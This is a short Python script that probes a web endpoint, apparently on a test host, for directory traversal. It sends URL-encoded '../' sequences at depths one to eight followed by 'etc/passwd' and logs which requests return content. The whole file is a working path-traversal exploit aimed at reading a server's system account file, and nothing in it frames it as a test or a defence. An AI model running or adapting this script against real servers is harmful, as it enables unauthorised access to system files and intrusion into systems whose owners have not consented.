import requests

TARGET = "https://app.example.test/experiment/models/preview/default/0/"


def sweep_depths(max_depth=8):
    hits = []
    for depth in range(1, max_depth + 1):
        path = "%2e%2e%2f" * depth + "etc%2fpasswd"
        resp = requests.get(TARGET + path, timeout=5)
        if resp.status_code == 200 and resp.content:
            hits.append((depth, len(resp.content)))
    return hits


if __name__ == "__main__":
    for depth, size in sweep_depths():
        print(f"depth={depth} bytes={size}")
